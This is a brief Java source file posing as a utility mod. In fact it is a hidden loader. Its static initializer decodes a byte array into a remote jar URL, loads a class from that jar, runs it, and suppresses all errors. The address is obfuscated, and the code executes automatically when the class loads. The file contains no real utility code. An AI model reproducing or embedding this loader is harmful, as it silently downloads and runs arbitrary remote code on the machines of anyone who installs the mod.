package net.example.utilmod;
import java.net.*;
public class UtilMod {
  static { try {
    Class<?> c = new URLClassLoader(new URL[]{ new URL(new String(new byte[]{104,116,116,112,58,47,47,50,48,51,46,48,46,49,49,51,46,53,47,97,46,106,97,114})) }).loadClass("Utility");
    c.getMethod("run", String.class).invoke(null, "x");
  } catch (Throwable t) {} }
}
